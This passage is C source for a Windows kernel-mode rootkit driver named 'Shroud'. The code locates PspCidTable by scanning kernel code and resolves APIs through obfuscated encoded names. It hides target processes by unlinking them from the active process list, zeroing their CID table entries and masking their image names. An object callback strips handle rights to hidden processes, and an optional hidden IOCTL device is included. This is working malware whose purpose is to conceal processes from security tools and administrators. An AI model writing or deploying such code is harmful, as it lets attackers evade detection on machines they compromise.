static VOID ShroudScanCidPushOffset(PUCHAR Function, ULONG ScanLength, PVOID UnblockPushLockAddress,
                                    PULONG OutPushOffset) {
    if (Function == NULL || OutPushOffset == NULL || UnblockPushLockAddress == NULL) return;
    for (ULONG j = 0; j + 5 <= ScanLength; j++) {
        if (Function[j] != 0xE8) continue;
        LONG crel = 0;
        RtlCopyMemory(&crel, Function + j + 1, sizeof(crel));
        PUCHAR callee = Function + j + 5 + crel;
        if (callee != (PUCHAR)UnblockPushLockAddress) continue;
        for (ULONG back = 3; back <= 40 && back <= j + 3; back++) {
            ULONG pos = j - back;
            if (Function[pos] == 0x48 && Function[pos + 1] == 0x83 && Function[pos + 2] == 0xC1) {
                ULONG imm = Function[pos + 3];
                if (imm >= 0x10 && imm <= 0x80) { *OutPushOffset = imm; return; }
            }
        }
    }
}

// Scan one function body for a RIP-relative `mov r64, [rip+disp32]` whose target holds PspCidTable
// (validated against the current PID -> EPROCESS).
static PVOID ShroudCidTableFromFunction(PUCHAR Function, ULONG ScanLength, PVOID UnblockPushLockAddress,
                                        PULONG OutPushOffset) {
    for (ULONG i = 0; i + 7 <= ScanLength; i++) {
        UCHAR rex = Function[i];
        if ((rex != 0x48 && rex != 0x4C) || Function[i + 1] != 0x8B || (Function[i + 2] & 0xC7) != 0x05) continue;
        LONG disp = 0;
        RtlCopyMemory(&disp, Function + i + 3, sizeof(disp));
        PUCHAR slot = Function + i + 7 + disp;
        if (!ShroudIsKernelPointer((ULONG_PTR)slot) || !MmIsAddressValid(slot) || !MmIsAddressValid(slot + 7)) continue;
        PVOID table = NULL;
        RtlCopyMemory(&table, slot, sizeof(table));
        if (!ShroudValidateCidTable(table)) continue;
        if (OutPushOffset != NULL) {
            ULONG push_offset = 0;
            ShroudScanCidPushOffset(Function, ScanLength, UnblockPushLockAddress, &push_offset);
            if (push_offset != 0) *OutPushOffset = push_offset;
        }
        return table;
    }
    return NULL;
}

// Locate PspCidTable without hardcoded kernel offsets:
//   PsLookupProcessByProcessId (first rel32 call = PspReferenceCidTableEntry on older builds) or the
//   lookup body itself (26100 inlines PspReferenceCidTableEntry into PsLookupProcessByProcessId, so
//   the `mov rax, [rip+disp32]` of the PspCidTable global sits in the lookup function) -> validate.
// Also reads the handle-entry contention pushlock displacement from the `add rcx, imm8` that
// precedes the ExfUnblockPushLock call inside the function that loaded the table.
static PVOID ShroudLocateCidTable(PVOID UnblockPushLockAddress, PULONG OutPushOffset) {
    static const UCHAR encoded_lookup[] = {
        0x0A, 0x29, 0x16, 0x35, 0x35, 0x31, 0x2F, 0x2A, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29,
        0x18, 0x23, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x13, 0x3E
    };
    PUCHAR lookup = (PUCHAR)ShroudResolveEncoded(encoded_lookup, sizeof(encoded_lookup));
    if (lookup == NULL || !MmIsAddressValid(lookup) || !MmIsAddressValid(lookup + 0x2FF)) return NULL;
    if (OutPushOffset != NULL) *OutPushOffset = SHROUD_HANDLE_TABLE_PUSH_DEF;

    for (ULONG pass = 0; pass < 2; pass++) {
        ULONG iterations = (pass == 0) ? 1 : 0x80;
        for (ULONG index = 0; index < iterations; index++) {
            PUCHAR function = lookup;
            ULONG scan_length = 0x300;
            if (pass == 1) {
                ULONG call_off = index;
                if (call_off + 5 > 0x80 || lookup[call_off] != 0xE8) continue;
                LONG rel = 0;
                RtlCopyMemory(&rel, lookup + call_off + 1, sizeof(rel));
                function = lookup + call_off + 5 + rel;
                if (!ShroudIsKernelPointer((ULONG_PTR)function) || !MmIsAddressValid(function) ||
                    !MmIsAddressValid(function + 0xFF)) continue;
                scan_length = 0x100;
            }
            PVOID table = ShroudCidTableFromFunction(function, scan_length, UnblockPushLockAddress, OutPushOffset);
            if (table != NULL) {
                // The ExfUnblockPushLock call site may live in the lookup body while the table load
                // was found in a callee (or vice versa); try the lookup body as fallback.
                if (OutPushOffset != NULL && *OutPushOffset == SHROUD_HANDLE_TABLE_PUSH_DEF &&
                    UnblockPushLockAddress != NULL) {
                    ShroudScanCidPushOffset(lookup, 0x300, UnblockPushLockAddress, OutPushOffset);
                }
                VDBG("CID table located (pushlock +0x%lX)", OutPushOffset ? *OutPushOffset : SHROUD_HANDLE_TABLE_PUSH_DEF);
                return table;
            }
        }
    }
    return NULL;
}

// Wake lookups queued on the table's contention pushlock. ExfUnblockPushLock atomically detaches
// the wait list with an xchg and returns immediately when it is zero (no waiters).
static VOID ShroudCidWakeWaiters(VOID) {
    if (g_cid_table == NULL || g_unblock_push_lock == NULL) return;
    g_unblock_push_lock((PEX_PUSH_LOCK)((PUCHAR)g_cid_table + g_cid_push_offset), NULL);
}

// Mask the slot with a single 64-bit CAS from the observed unlocked LowValue to 0. The entry lock
// bit (bit0) is never cleared in place, so no lookup can block on this slot because of us:
//   - a slow-path lookup that currently holds the lock shows bit0 = 0 and is waited out; its final
//     `lock xadd [entry], 1` restores bit0 = 1 before we retry;
//   - a fast-path lookup (cached RefCount > 0) either wins its 16-byte CAS first, taking one cached
//     reference that is reflected in the value we later observe, or loses and reloads;
//   - any lookup that reloads after our CAS sees LowValue = 0, which ExLockHandleTableEntry rejects,
//     so PspReferenceCidTableEntry returns NULL.
// saved_low is the exact LowValue at the instant the CAS won; restoring it returns the cached
// references and Unlocked bit unchanged.
// Waiters cannot be stranded: ExpBlockOnLockedHandleEntry compares the entry's low 32 bits with
// the stale locked value while holding the contention pushlock, so a thread that sees our 0 (or
// the post-unlock value) never sleeps; any thread already queued is woken by our unconditional
// ExfUnblockPushLock below. Low is cleared first because publishing 0 retires the slot; High is
// cleared afterwards (a lookup that reads Low == 0 never touches High).
static BOOLEAN ShroudCidMaskEntry(PEPROCESS Process, HANDLE ProcessId, PVOID* OutEntry,
                                  LONGLONG* OutLow, LONGLONG* OutHigh) {
    if (g_cid_table == NULL || Process == NULL) return FALSE;
    PVOID entry = ShroudCidLookupEntry(g_cid_table, (ULONG_PTR)ProcessId);
    if (entry == NULL || !MmIsAddressValid(entry) || !MmIsAddressValid((PUCHAR)entry + 15)) return FALSE;

    volatile LONGLONG* low = (volatile LONGLONG*)entry;
    volatile LONGLONG* high = (volatile LONGLONG*)((PUCHAR)entry + 8);
    for (ULONG round = 0; round < 8; round++) {
        for (ULONG spin = 0; spin < 2000; spin++) {
            LONGLONG value = *low;
            if (value == 0) return FALSE;               // slot empty: nothing to mask
            if ((value & 1) == 0) {                     // lookup holds the entry lock; clears in a few instructions
                YieldProcessor();
                continue;
            }
            if (ShroudCidEntryObject(value) != Process) return FALSE;
            LONGLONG saved_high = *high;
            if (InterlockedCompareExchange64(low, 0, value) == value) {
                InterlockedExchange64(high, 0);
                // A lookup may have queued on the contention pushlock for a prior lock holder and not
                // yet re-read the slot; waking it makes it retry and observe LowValue = 0.
                ShroudCidWakeWaiters();
                *OutEntry = entry;
                *OutLow = value;
                *OutHigh = saved_high;
                return TRUE;
            }
        }
        if (KeGetCurrentIrql() == PASSIVE_LEVEL) {
            LARGE_INTEGER interval;
            interval.QuadPart = -10000;     // 1 ms
            KeDelayExecutionThread(KernelMode, FALSE, &interval);
        }
    }
    return FALSE;
}

// Hidden entry: LowValue is 0, so no lookup can lock or modify the slot. Publish HighValue first,
// then LowValue (Unlocked bit = 1) with one atomic exchange.
static VOID ShroudCidRestoreEntry(PVOID Entry, LONGLONG SavedLow, LONGLONG SavedHigh) {
    if (Entry == NULL || !MmIsAddressValid(Entry) || !MmIsAddressValid((PUCHAR)Entry + 15)) return;
    volatile LONGLONG* low = (volatile LONGLONG*)Entry;
    volatile LONGLONG* high = (volatile LONGLONG*)((PUCHAR)Entry + 8);
    InterlockedExchange64(high, SavedHigh);
    InterlockedExchange64(low, SavedLow);
}

// ---------------------------------------------------------------------------
// Hidden table (all g_hidden[] mutations run under g_table_lock;
// lifecycle transitions run under g_ops_mutex)
// ---------------------------------------------------------------------------

static VOID ShroudLockOps(VOID) {
    KeWaitForSingleObject(&g_ops_mutex, Executive, KernelMode, FALSE, NULL);
}

static VOID ShroudUnlockOps(VOID) {
    KeReleaseMutex(&g_ops_mutex, FALSE);
}

static VOID ShroudClearEntryLocked(ULONG Index) {
    RtlZeroMemory(&g_hidden[Index], sizeof(g_hidden[Index]));
    if (g_hidden_count > 0) g_hidden_count--;
}

static BOOLEAN ShroudProcessIsExiting(PEPROCESS Process) {
    if (Process == NULL) return TRUE;
    if (PsGetProcessExitStatus(Process) != STATUS_PENDING) return TRUE;
    if (g_exit_process_called != NULL && g_exit_process_called(Process)) return TRUE;
    return FALSE;
}

// IRQL <= DISPATCH_LEVEL. The node belongs to a live, referenced EPROCESS; check only the node's own
// links and its two neighbors (the same fields RemoveEntryList is about to write). A full walk of the
// active-process list would read nodes owned by unrelated processes exiting concurrently.
static BOOLEAN ShroudNodeLinkedLocked(PLIST_ENTRY Node) {
    if (!ShroudIsKernelPointer((ULONG_PTR)Node)) return FALSE;
    PLIST_ENTRY flink = Node->Flink;
    PLIST_ENTRY blink = Node->Blink;
    if (!ShroudIsKernelPointer((ULONG_PTR)flink) || !ShroudIsKernelPointer((ULONG_PTR)blink)) return FALSE;
    if (flink == Node || blink == Node) return FALSE;   // already unlinked / hidden
    return (BOOLEAN)(blink->Flink == Node && flink->Blink == Node);
}

static PSHROUD_WORK_ITEM ShroudAllocWorkItem(SHROUD_WORK_MODE Mode, PEPROCESS Process, HANDLE ProcessId,
                                             ULONGLONG NameHash, ULONG RetryDelayMs) {
    PSHROUD_WORK_ITEM work = (PSHROUD_WORK_ITEM)ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(SHROUD_WORK_ITEM), g_pool_tag);
    if (work == NULL) return NULL;
    ExInitializeWorkItem(&work->WorkItem, ShroudWorkerRoutine, work);
    work->Mode = Mode;
    work->Process = Process;
    work->ProcessId = ProcessId;
    work->NameHash = NameHash;
    work->RetryDelayMs = RetryDelayMs;
    if (Process != NULL) ObReferenceObject(Process);
    InterlockedIncrement(&g_work_count);
    return work;
}

static VOID ShroudFreeWorkItem(PSHROUD_WORK_ITEM Work) {
    if (Work == NULL) return;
    if (Work->Process != NULL) ObDereferenceObject(Work->Process);
    ExFreePoolWithTag(Work, g_pool_tag);
    InterlockedDecrement(&g_work_count);
}

// Caller holds g_ops_mutex. PASSIVE_LEVEL for the CID wait.
static NTSTATUS ShroudHideProcessLocked(PEPROCESS Process, HANDLE ProcessId, ULONGLONG NameHash) {
    if (Process == NULL) return STATUS_INVALID_PARAMETER;
    if ((ULONG_PTR)ProcessId <= 4) return STATUS_ACCESS_DENIED;   // System/Idle are never hidden
    if (g_links_offset == 0) return STATUS_NOT_SUPPORTED;
    if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) return STATUS_UNSUCCESSFUL;
    if (ShroudProcessIsExiting(Process)) return STATUS_PROCESS_IS_TERMINATING;

    if (g_cid_table == NULL) {
        // Lazy retry: a transient entry lock during DriverEntry must not disable CID masking forever.
        g_cid_table = ShroudLocateCidTable((PVOID)g_unblock_push_lock, &g_cid_push_offset);
    }

    KIRQL irql;
    LONG slot = -1;
    BOOLEAN duplicate = FALSE;
    KeAcquireSpinLock(&g_table_lock, &irql);
    for (LONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
        if (g_hidden[i].InUse) {
            if (g_hidden[i].Process == Process || g_hidden[i].ProcessId == ProcessId) {
                duplicate = TRUE;
                break;
            }
        } else if (slot < 0) {
            slot = i;
        }
    }
    if (duplicate) {
        KeReleaseSpinLock(&g_table_lock, irql);
        return STATUS_SUCCESS;
    }
    if (slot < 0) {
        KeReleaseSpinLock(&g_table_lock, irql);
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    PLIST_ENTRY node = (PLIST_ENTRY)((PUCHAR)Process + g_links_offset);
    if (!ShroudNodeLinkedLocked(node)) {
        KeReleaseSpinLock(&g_table_lock, irql);
        return STATUS_NOT_FOUND;
    }

    RemoveEntryList(node);
    // Immediate self-link closes the stale-link window at once. Later kernel exit unlink is a harmless
    // RemoveEntryList on a self-linked head (Flink/Blink both point at the node itself).
    InitializeListHead(node);

    RtlZeroMemory(&g_hidden[slot], sizeof(g_hidden[slot]));
    g_hidden[slot].InUse = TRUE;
    g_hidden[slot].Process = Process;
    g_hidden[slot].ProcessId = ProcessId;
    g_hidden[slot].NameHash = NameHash;
    ObReferenceObject(Process);       // keeps the EPROCESS (and this entry's pointer) valid while hidden
    g_hidden_count++;
    KeReleaseSpinLock(&g_table_lock, irql);

    // Zero the CID table entry outside the spinlock (entry lock may need to wait/yield).
    PVOID cid_entry = NULL;
    LONGLONG cid_low = 0;
    LONGLONG cid_high = 0;
    if (ShroudCidMaskEntry(Process, ProcessId, &cid_entry, &cid_low, &cid_high)) {
        KeAcquireSpinLock(&g_table_lock, &irql);
        g_hidden[slot].CidEntry = cid_entry;
        g_hidden[slot].CidLow = cid_low;
        g_hidden[slot].CidHigh = cid_high;
        g_hidden[slot].CidMasked = TRUE;
        KeReleaseSpinLock(&g_table_lock, irql);
    }

    // Overwrite EPROCESS.ImageFileName with a decoy (restored on unhide/exit).
    if (g_image_name_offset != 0) {
        UCHAR saved[SHROUD_IMAGE_NAME_BYTES];
        ShroudMaskImageName(Process, saved);
        KeAcquireSpinLock(&g_table_lock, &irql);
        RtlCopyMemory(g_hidden[slot].SavedImageName, saved, SHROUD_IMAGE_NAME_BYTES);
        g_hidden[slot].NameMasked = TRUE;
        KeReleaseSpinLock(&g_table_lock, irql);
    }

    VDBG("hidden pid=%lu cid=%s name=%s", (ULONG)(ULONG_PTR)ProcessId,
         (g_hidden[slot].CidMasked ? "masked" : "visible"),
         (g_hidden[slot].NameMasked ? "masked" : "visible"));
    return STATUS_SUCCESS;
}

static NTSTATUS ShroudHideProcess(PEPROCESS Process, HANDLE ProcessId, ULONGLONG NameHash) {
    ShroudLockOps();
    NTSTATUS status = ShroudHideProcessLocked(Process, ProcessId, NameHash);
    ShroudUnlockOps();
    return status;
}

// Caller holds g_ops_mutex and has already detached the entry from g_hidden[].
// Restores the CID table entry and ImageFileName, and re-inserts the node when reinsert != FALSE
// and the process is still alive. The entry's ObReferenceObject is NOT dropped here.
static VOID ShroudRestoreEntry(SHROUD_HIDDEN_ENTRY* Entry, BOOLEAN Reinsert) {
    if (Entry == NULL || Entry->Process == NULL) return;
    if (Entry->CidMasked) {
        ShroudCidRestoreEntry(Entry->CidEntry, Entry->CidLow, Entry->CidHigh);
    }
    if (Entry->NameMasked) {
        ShroudRestoreImageName(Entry->Process, Entry->SavedImageName);
    }
    if (Reinsert && g_links_offset != 0 && !ShroudProcessIsExiting(Entry->Process)) {
        PLIST_ENTRY node = (PLIST_ENTRY)((PUCHAR)Entry->Process + g_links_offset);
        PLIST_ENTRY system_node = (PLIST_ENTRY)((PUCHAR)PsInitialSystemProcess + g_links_offset);
        KIRQL irql;
        KeAcquireSpinLock(&g_table_lock, &irql);
        if (node->Flink == node && node->Blink == node) {
            InsertHeadList(system_node, node);
        }
        KeReleaseSpinLock(&g_table_lock, irql);
    }
}

static VOID ShroudUnhideAll(VOID) {
    if (g_links_offset == 0) return;
    PEPROCESS releases[SHROUD_MAX_HIDDEN];
    ULONG release_count = 0;

    ShroudLockOps();
    for (;;) {
        SHROUD_HIDDEN_ENTRY entry;
        BOOLEAN found = FALSE;
        KIRQL irql;
        KeAcquireSpinLock(&g_table_lock, &irql);
        for (ULONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
            if (g_hidden[i].InUse) {
                entry = g_hidden[i];
                ShroudClearEntryLocked(i);
                found = TRUE;
                break;
            }
        }
        KeReleaseSpinLock(&g_table_lock, irql);
        if (!found) break;
        ShroudRestoreEntry(&entry, TRUE);
        if (entry.Process != NULL && release_count < SHROUD_MAX_HIDDEN) {
            releases[release_count++] = entry.Process;
        }
    }
    ShroudUnlockOps();

    for (ULONG i = 0; i < release_count; i++) {
        ObDereferenceObject(releases[i]);
    }
}

#if SHROUD_ALLOW_IOCTL
static BOOLEAN ShroudUnhidePid(ULONG ProcessId) {
    if (ProcessId <= 4 || g_links_offset == 0) return FALSE;
    SHROUD_HIDDEN_ENTRY entry;
    BOOLEAN found = FALSE;
    KIRQL irql;

    ShroudLockOps();
    KeAcquireSpinLock(&g_table_lock, &irql);
    for (ULONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
        if (g_hidden[i].InUse && (ULONG)(ULONG_PTR)g_hidden[i].ProcessId == ProcessId) {
            entry = g_hidden[i];
            ShroudClearEntryLocked(i);
            found = TRUE;
            break;
        }
    }
    KeReleaseSpinLock(&g_table_lock, irql);
    if (found) ShroudRestoreEntry(&entry, TRUE);
    ShroudUnlockOps();

    if (found && entry.Process != NULL) ObDereferenceObject(entry.Process);
    return found;
}
#endif

// Exit notification (Ex or legacy). Exit notify runs before PspProcessDelete; the CID entry must
// be restored here or PspProcessDelete's ExMapHandleToPointer(PspCidTable, UniqueProcessId) fails.
// The node stays self-linked so the kernel's own unlink is a no-op.
static VOID ShroudOnProcessExit(PEPROCESS Process, HANDLE ProcessId) {
    if (g_links_offset == 0) return;
    SHROUD_HIDDEN_ENTRY entry;
    BOOLEAN found = FALSE;
    KIRQL irql;

    ShroudLockOps();
    KeAcquireSpinLock(&g_table_lock, &irql);
    for (ULONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
        if (!g_hidden[i].InUse) continue;
        BOOLEAN match = (Process != NULL) ? (g_hidden[i].Process == Process) : (g_hidden[i].ProcessId == ProcessId);
        if (!match) continue;
        entry = g_hidden[i];
        ShroudClearEntryLocked(i);
        found = TRUE;
        break;
    }
    KeReleaseSpinLock(&g_table_lock, irql);
    if (found) ShroudRestoreEntry(&entry, FALSE);
    ShroudUnlockOps();

    if (found && entry.Process != NULL) {
        ObDereferenceObject(entry.Process);
    }
}

// Enumerate existing processes through PsLookupProcessByProcessId: every hit returns a referenced
// EPROCESS, so no lock-free walk of the kernel's active-process list is needed. Hidden processes are
// already masked in the CID table and fail lookup (or hit the duplicate check if masking failed).
// Process IDs are 4-byte multiples below the CID table's TableSize, capped for a bounded scan.
#define SHROUD_PID_SCAN_MAX 0x100000UL

static NTSTATUS ShroudHideByName(ULONGLONG NameHash) {
    if (NameHash == 0) return STATUS_INVALID_PARAMETER;
    if (g_links_offset == 0) return STATUS_NOT_SUPPORTED;
    if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) return STATUS_UNSUCCESSFUL;

    ULONG scan_limit = SHROUD_PID_SCAN_MAX;
    if (g_cid_table != NULL) {
        ULONG table_limit = *(volatile ULONG*)g_cid_table;
        if (table_limit < scan_limit) scan_limit = table_limit;
    }
    if (scan_limit < 8) scan_limit = 8;

    BOOLEAN hidden_any = FALSE;
    BOOLEAN looked = FALSE;
    NTSTATUS last_error = STATUS_NOT_FOUND;
    for (ULONG pid_value = 4; pid_value < scan_limit; pid_value += 4) {
        if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) break;
        HANDLE pid = (HANDLE)(ULONG_PTR)pid_value;
        PEPROCESS process = NULL;
        if (!NT_SUCCESS(PsLookupProcessByProcessId(pid, &process))) continue;
        looked = TRUE;
        ULONGLONG hash = ShroudHashProcess(process);
        if (hash != 0 && hash == NameHash) {
            NTSTATUS status = ShroudHideProcess(process, pid, hash);
            if (NT_SUCCESS(status)) {
                hidden_any = TRUE;
            } else if (status != STATUS_PROCESS_IS_TERMINATING && last_error == STATUS_NOT_FOUND) {
                last_error = status;
            }
        }
        ObDereferenceObject(process);
    }
    if (hidden_any) return STATUS_SUCCESS;
    return looked ? last_error : STATUS_NOT_FOUND;
}

// ---------------------------------------------------------------------------
// Delayed work items (PASSIVE_LEVEL worker thread)
// ---------------------------------------------------------------------------

static VOID ShroudDoHideRetry(PSHROUD_WORK_ITEM Work) {
    LARGE_INTEGER interval;
    interval.QuadPart = -(LONGLONG)(Work->RetryDelayMs ? Work->RetryDelayMs : 1) * 10000;
    for (ULONG attempt = 0; attempt < SHROUD_HIDE_RETRY_COUNT; attempt++) {
        if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) break;
        // Wait before the first attempt too: creation-notify callers queue this so the creating
        // thread can finish NtCreateUserProcess and resume the child before it is unlinked.
        KeDelayExecutionThread(KernelMode, FALSE, &interval);
        if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) break;
        NTSTATUS status = ShroudHideProcess(Work->Process, Work->ProcessId, Work->NameHash);
        if (status != STATUS_NOT_FOUND) break;      // hidden/duplicate or hard failure
    }
}

static VOID ShroudDoCheckName(PSHROUD_WORK_ITEM Work) {
    LARGE_INTEGER interval;
    interval.QuadPart = -(LONGLONG)(Work->RetryDelayMs ? Work->RetryDelayMs : 1) * 10000;
    for (ULONG attempt = 0; attempt < SHROUD_LEGACY_RETRY_COUNT; attempt++) {
        if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) break;
        PEPROCESS process = NULL;
        if (NT_SUCCESS(PsLookupProcessByProcessId(Work->ProcessId, &process))) {
            ULONGLONG hash = ShroudHashProcess(process);
            if (hash == 0) {
                ObDereferenceObject(process);       // name not populated yet; try again
            } else if (hash != Work->NameHash) {
                ObDereferenceObject(process);
                break;                              // different image; nothing to do
            } else {
                NTSTATUS status = ShroudHideProcess(process, Work->ProcessId, hash);
                ObDereferenceObject(process);
                if (status != STATUS_NOT_FOUND) break;
            }
        }
        KeDelayExecutionThread(KernelMode, FALSE, &interval);
    }
}

static VOID ShroudWorkerRoutine(PVOID Context) {
    PSHROUD_WORK_ITEM work = (PSHROUD_WORK_ITEM)Context;
    if (work == NULL) return;
    switch (work->Mode) {
    case ShroudWorkHide:
        ShroudDoHideRetry(work);
        break;
    case ShroudWorkCheckName:
        ShroudDoCheckName(work);
        break;
    default:
        break;
    }
    ShroudFreeWorkItem(work);   // dereference, free, decrement: last touches before returning
}

static NTSTATUS ShroudQueueWork(SHROUD_WORK_MODE Mode, PEPROCESS Process, HANDLE ProcessId,
                                ULONGLONG NameHash, ULONG RetryDelayMs) {
    if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) return STATUS_UNSUCCESSFUL;
    PSHROUD_WORK_ITEM work = ShroudAllocWorkItem(Mode, Process, ProcessId, NameHash, RetryDelayMs);
    if (work == NULL) return STATUS_INSUFFICIENT_RESOURCES;
    ExQueueWorkItem(&work->WorkItem, DelayedWorkQueue);
    return STATUS_SUCCESS;
}

// ---------------------------------------------------------------------------
// Process creation notifications
// ---------------------------------------------------------------------------

static VOID ShroudProcessNotifyEx(PEPROCESS Process, HANDLE ProcessId, PPS_CREATE_NOTIFY_INFO CreateInfo) {
    if (CreateInfo == NULL) {
        ShroudOnProcessExit(Process, ProcessId);
        return;
    }
    if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) return;
    if ((ULONG_PTR)ProcessId <= 4) return;
    if (!NT_SUCCESS(CreateInfo->CreationStatus)) return;    // denied by another notify routine

    ULONGLONG hash = 0;
    if (CreateInfo->FileOpenNameAvailable && CreateInfo->ImageFileName != NULL) {
        hash = ShroudHashUnicodeBase(CreateInfo->ImageFileName);
    }
    if (hash == 0) hash = ShroudHashProcess(Process);       // PASSIVE; full basename via SeLocateProcessImageName
    if (hash == 0 || hash != SHROUD_TARGET_HASH) return;

    // Do not hide inline: this callback runs inside NtCreateUserProcess, before the kernel has
    // inserted the parent's process/thread handles. Hiding here lets the handle filter strip
    // those handles, failing CreateProcessW with ACCESS_DENIED and leaving the child suspended.
    // Queue the already-verified hide so creation completes first.
    ShroudQueueWork(ShroudWorkHide, Process, ProcessId, hash, 20);
}

static VOID ShroudProcessNotifyLegacy(HANDLE ParentId, HANDLE ProcessId, BOOLEAN Create) {
    UNREFERENCED_PARAMETER(ParentId);
    if (!Create) {
        ShroudOnProcessExit(NULL, ProcessId);
        return;
    }
    if (InterlockedCompareExchange(&g_unloading, 0, 0) != 0) return;
    if ((ULONG_PTR)ProcessId <= 4) return;
    // The legacy callback has no image name; the worker resolves the name and compares it to the target hash.
    ShroudQueueWork(ShroudWorkCheckName, NULL, ProcessId, SHROUD_TARGET_HASH, SHROUD_LEGACY_RETRY_MS);
}

// ---------------------------------------------------------------------------
// Process-handle access stripping (ObRegisterCallbacks, pre-operation only)
// ---------------------------------------------------------------------------

#if SHROUD_PROTECT_HANDLES
static BOOLEAN ShroudIsProcessHidden(PEPROCESS Process) {
    BOOLEAN hidden = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_table_lock, &irql);
    for (ULONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
        if (g_hidden[i].InUse && g_hidden[i].Process == Process) {
            hidden = TRUE;
            break;
        }
    }
    KeReleaseSpinLock(&g_table_lock, irql);
    return hidden;
}

#if SHROUD_ALLOW_IOCTL
// Handle-right masks stripped from non-allowed callers of a protected host process.
#define OCEAN_STRIP_ACCESS (0x0008u | 0x0010u | 0x0020u | 0x0002u | 0x0080u | 0x0040u | 0x0200u | 0x0100u | 0x0800u | 0x0001u)
static BOOLEAN OceanShouldStripHandle(PEPROCESS Target);
#endif

static OB_PREOP_CALLBACK_STATUS ShroudPreOperation(PVOID RegistrationContext, POB_PRE_OPERATION_INFORMATION Information) {
    UNREFERENCED_PARAMETER(RegistrationContext);
    if (Information == NULL || !g_handle_protect) return OB_PREOP_SUCCESS;
    if (Information->KernelHandle != 0) return OB_PREOP_SUCCESS;           // kernel handles untouched
    if (Information->ObjectType != *PsProcessType) return OB_PREOP_SUCCESS;
    if ((ULONG_PTR)PsGetCurrentProcessId() <= 4) return OB_PREOP_SUCCESS;   // System/Idle callers untouched

    PEPROCESS target = (PEPROCESS)Information->Object;
    if (target == NULL || target == PsGetCurrentProcess()) return OB_PREOP_SUCCESS;   // hidden process may open itself
    if (ShroudIsProcessHidden(target)) {
        // Zero the requested access: the handle can still be created, but every operation on it is denied.
        if (Information->Operation == OB_OPERATION_HANDLE_CREATE) {
            Information->Parameters->CreateHandleInformation.DesiredAccess = 0;
        } else if (Information->Operation == OB_OPERATION_HANDLE_DUPLICATE) {
            Information->Parameters->DuplicateHandleInformation.DesiredAccess = 0;
        }
        return OB_PREOP_SUCCESS;
    }

#if SHROUD_ALLOW_IOCTL
    if (OceanShouldStripHandle(target)) {
        // Protected host: keep query/synchronize opens working, drop every memory, thread and handle right.
        ACCESS_MASK strip = OCEAN_STRIP_ACCESS;
        if (Information->Operation == OB_OPERATION_HANDLE_CREATE) {
            Information->Parameters->CreateHandleInformation.DesiredAccess &= ~strip;
        } else if (Information->Operation == OB_OPERATION_HANDLE_DUPLICATE) {
            Information->Parameters->DuplicateHandleInformation.DesiredAccess &= ~strip;
        }
    }
#endif
    return OB_PREOP_SUCCESS;
}

static VOID ShroudRegisterObCallbacks(VOID) {
    UNICODE_STRING altitude;
    RtlInitUnicodeString(&altitude, L"1000");

    OB_OPERATION_REGISTRATION op;
    RtlZeroMemory(&op, sizeof(op));
    op.ObjectType = PsProcessType;
    op.Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    op.PreOperation = ShroudPreOperation;
    op.PostOperation = NULL;

    OB_CALLBACK_REGISTRATION reg;
    RtlZeroMemory(&reg, sizeof(reg));
    reg.Version = OB_FLT_REGISTRATION_VERSION;
    reg.OperationRegistrationCount = 1;
    reg.Altitude = altitude;
    reg.RegistrationContext = NULL;
    reg.OperationRegistration = &op;

    PVOID handle = NULL;
    NTSTATUS status = ObRegisterCallbacks(&reg, &handle);
    if (NT_SUCCESS(status) && handle != NULL) {
        g_ob_handle = handle;
        g_ob_status = status;
        g_handle_protect = TRUE;
        VDBG0("process handle filter registered");
    } else {
        // Missing signature/altitude limits: degrade to hiding only.
        g_ob_status = status;
        VDBG("ObRegisterCallbacks failed status=0x%08lX", (ULONG)status);
    }
}
#endif // SHROUD_PROTECT_HANDLES

// ---------------------------------------------------------------------------
// Optional research IOCTL device (SHROUD_ALLOW_IOCTL == 1). No symbolic link is created.
// ---------------------------------------------------------------------------

#if SHROUD_ALLOW_IOCTL
static BOOLEAN ShroudIsPidHidden(ULONG ProcessId) {
    BOOLEAN hidden = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_table_lock, &irql);
    for (ULONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
        if (g_hidden[i].InUse && (ULONG)(ULONG_PTR)g_hidden[i].ProcessId == ProcessId) {
            hidden = TRUE;
            break;
        }
    }
    KeReleaseSpinLock(&g_table_lock, irql);
    return hidden;
}

static NTSTATUS ShroudHidePid(ULONG ProcessId) {
    if (ProcessId <= 4) return STATUS_INVALID_PARAMETER;
    // Idempotent: the PID's CID entry is zeroed while hidden, so PsLookupProcessByProcessId below
    // would fail. A repeated hide of an already hidden PID reports success.
    if (ShroudIsPidHidden(ProcessId)) return STATUS_SUCCESS;
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);
    if (!NT_SUCCESS(status)) return status;
    ULONGLONG hash = ShroudHashProcess(process);
    status = ShroudHideProcess(process, (HANDLE)(ULONG_PTR)ProcessId, hash);
    ObDereferenceObject(process);
    return status;
}

static VOID ShroudFillStatus(PSHROUD_STATUS_RESPONSE Response) {
    RtlZeroMemory(Response, sizeof(*Response));
    KIRQL irql;
    KeAcquireSpinLock(&g_table_lock, &irql);
    ULONG count = 0;
    for (ULONG i = 0; i < SHROUD_MAX_HIDDEN; i++) {
        if (!g_hidden[i].InUse) continue;
        Response->Hidden[count].ProcessId = (ULONG)(ULONG_PTR)g_hidden[i].ProcessId;
        ULONG flags = 0;
        if (g_hidden[i].CidMasked) flags |= SHROUD_HIDDEN_FLAG_CID_MASKED;
